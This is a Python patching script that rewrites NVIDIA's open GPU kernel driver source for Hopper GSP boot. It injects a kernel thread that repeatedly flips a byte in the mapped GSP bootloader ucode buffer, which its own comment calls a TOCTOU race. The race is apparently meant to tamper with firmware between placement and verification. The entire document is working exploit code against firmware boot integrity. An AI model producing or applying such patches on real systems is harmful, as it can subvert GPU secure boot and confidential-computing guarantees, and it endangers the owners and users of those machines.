q="/root/src580/src/nvidia/src/kernel/gpu/gsp/arch/hopper/kernel_gsp_gh100.c"
t=open(q).read()
a="#include \"rmconfig.h\"\n"
assert t.count(a)==1
t=t.replace(a, a+"#include <linux/kthread.h>\n#include <linux/delay.h>\n",1)
hdr="NV_STATUS\nkgspPopulateWprMeta_GH100\n"
assert t.count(hdr)==1
code="""/* BF16 TOCTOU race on the bootloader buffer */
#ifndef BF16_RACE
#define BF16_RACE 1
#endif
#ifndef BF16_RACE_OFF
#define BF16_RACE_OFF 0x100
#endif
#ifndef BF16_RACE_US
#define BF16_RACE_US 5
#endif
#if BF16_RACE
static struct task_struct *bf16_race_thr;
static int bf16_race_started;
struct bf16_race_arg { OBJGPU *pGpu; KernelGsp *pKernelGsp; };
static struct bf16_race_arg bf16_race_arg;
static int bf16_race_fn(void *data)
{
    struct bf16_race_arg *a = (struct bf16_race_arg *)data;
    NvU8 *va = memdescMapInternal(a->pGpu, a->pKernelGsp->pGspRmBootUcodeMemdesc, TRANSFER_FLAGS_NONE);
    int i;
    NV_PRINTF(LEVEL_ERROR, \"BF16: RACE start va=%p off=0x%x us=%d\\n\", va, BF16_RACE_OFF, BF16_RACE_US);
    if (va != NULL) {
        for (i = 0; i < 80000; i++) { va[BF16_RACE_OFF] ^= 1; udelay(BF16_RACE_US); }
        memdescUnmapInternal(a->pGpu, a->pKernelGsp->pGspRmBootUcodeMemdesc, 0);
    }
    NV_PRINTF(LEVEL_ERROR, \"BF16: RACE done\\n\");
    return 0;
}
#endif

"""
t=t.replace(hdr, code+hdr,1)
anchor="""    pWprMeta->sysmemAddrOfBootloader =
        memdescGetPhysAddr(pKernelGsp->pGspRmBootUcodeMemdesc, AT_GPU, 0);
"""
assert t.count(anchor)==1
t=t.replace(anchor, anchor+"""#if BF16_RACE
    if (!bf16_race_started) {
        bf16_race_started = 1;
        bf16_race_arg.pGpu = pGpu;
        bf16_race_arg.pKernelGsp = pKernelGsp;
        bf16_race_thr = kthread_run(bf16_race_fn, &bf16_race_arg, \"bf16race\");
    }
#endif
""",1)
open(q,"w").write(t)
print("race patched")
